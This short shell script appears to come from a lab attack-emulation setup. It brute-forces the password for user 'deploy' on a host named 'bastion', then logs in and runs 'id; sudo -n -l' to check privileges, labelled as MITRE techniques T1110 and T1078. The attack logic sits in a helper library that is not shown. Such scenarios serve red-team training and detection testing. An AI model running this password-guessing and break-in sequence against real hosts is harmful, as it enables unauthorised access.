#!/bin/sh
# Guess passwords on the bastion, then log in with the one that works and look around (T1110 -> T1078).
STEP_TOTAL=2; . /lab/attacks/lib.sh
use_ip
step "Guessing passwords for 'deploy' on bastion"
guess bastion deploy
step "Logging in with the stolen password and looking around"
break_in bastion "id; sudo -n -l"
say "foothold established on bastion as $CREDS_USER"
done_attack "break-in finished"
